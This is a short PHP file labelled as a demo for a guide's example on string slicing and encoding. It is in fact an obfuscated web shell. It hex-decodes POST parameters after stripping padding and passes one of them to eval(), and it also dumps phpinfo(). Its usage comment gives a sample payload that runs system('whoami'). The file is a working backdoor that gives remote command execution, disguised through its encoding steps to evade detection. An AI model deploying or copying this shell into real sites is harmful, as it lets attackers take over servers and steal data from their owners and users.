<?php
// Demo for Guide 12.2 Example 2 | 手册 12.2 样例二（字符串截取+编解码转换+参数回调）
// 用法 Usage: POST num=2&Qxi*37yz=<hex_padded> 例如 num=2&Qxi*37yz=6173797374656d282777686f616d6927293b62
// 也可配合 example2_payload.py 一键生成参数
phpinfo();
class Car{
	function encode(){
		$num1=base64_encode($_POST['num']);
		$num=base64_decode($num1);
		echo "1";
		foreach($_POST as $k => $v){
			$_POST[$k] = pack("H*",(substr($v,$num,-$num)));
		}
		@$post=base64_encode($_POST['Qxi*37yz']);
		@$post1=base64_decode(@$post);
		return $post1;
	}
	function Xt(){
		return eval($this->encode());
	}
}
$t=new Car;
$t->Xt();
?>
